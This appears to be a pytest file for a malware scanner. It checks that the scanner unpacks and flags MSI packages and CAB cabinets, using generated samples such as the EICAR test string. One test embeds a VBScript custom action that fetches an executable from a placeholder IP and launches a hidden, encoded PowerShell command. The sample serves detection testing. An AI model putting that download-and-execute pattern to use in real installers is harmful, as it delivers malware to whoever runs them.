"""Windows Installer packages and cabinets. Generated harmless samples."""
import pytest

from zscan import libarchive, msi
from zscan.scanner import Scanner
from zscan.yara_engine import YaraEngine

from samples import EICAR, build_cab, build_cfb, build_msi, msi_stream_name

needs_cab = pytest.mark.skipif(not libarchive.available("cab"), reason="libarchive without CAB support")


@pytest.fixture(scope="module")
def scanner():
    s = Scanner(YaraEngine(community=False))
    s.own_hashes = frozenset()
    return s


def scan(scanner, tmp_path, name, data):
    p = tmp_path / name
    p.write_bytes(data)
    return scanner.scan_file(p)


def paths(rep):
    return [n.path.split("!", 1)[1] for n in rep.iter_tree() if "!" in n.path]


@pytest.mark.parametrize("name", ["demo.cab", "Binary.CustomActionDll", "Icon.app.ico", "_x", "a"])
def test_stream_names_decode(name):
    assert msi.decode_name(msi_stream_name(name)) == name
    assert msi.decode_name(msi_stream_name(name, table=True)) == "!" + name


@needs_cab
def test_cabinet_members_are_scanned(scanner, tmp_path):
    rep = scan(scanner, tmp_path, "drivers.cab", build_cab({"readme.txt": b"hello", "tools\\e.com": EICAR}))
    assert rep.file_type == "cab"
    assert [p.replace("\\", "/") for p in paths(rep)] == ["readme.txt", "tools/e.com"]
    assert rep.verdict == "malicious"


@needs_cab
def test_msi_cabinet_and_custom_action_streams(scanner, tmp_path):
    pkg = build_msi({"demo.cab": build_cab({"readme": b"hello", "tool": EICAR}),
                     "Binary.Script": b'Set s = CreateObject("WScript.Shell")\r\n'},
                    tables={"_StringData": b"ProductName", "CustomAction": b"\0" * 8})
    rep = scan(scanner, tmp_path, "setup.msi", pkg)
    assert "Windows Installer package" in [f.title for f in rep.findings]
    assert paths(rep) == ["demo.cab", "demo.cab!readme", "demo.cab!tool", "Binary.Script"]
    assert rep.verdict == "malicious"


def test_script_custom_action_is_checked(scanner, tmp_path):
    script = (b'Set x = CreateObject("MSXML2.XMLHTTP")\r\nx.Open "GET", "http://203.0.113.9/p.exe"\r\n'
              b'CreateObject("WScript.Shell").Run "powershell -w hidden -enc SQBFAFgA"\r\n')
    rep = scan(scanner, tmp_path, "update.msi", build_msi({"Binary.Upd": script}))
    child = [c for c in rep.children if c.path.endswith("!Binary.Upd")][0]
    assert child.verdict != "clean" and rep.verdict != "clean"


def test_plain_ole_documents_are_not_installers(scanner, tmp_path):
    doc = build_cfb({"WordDocument": b"\0" * 4096})
    assert not msi.is_msi(doc)
    rep = scan(scanner, tmp_path, "letter.doc", doc)
    assert rep.children == [] and "Windows Installer package" not in [f.title for f in rep.findings]
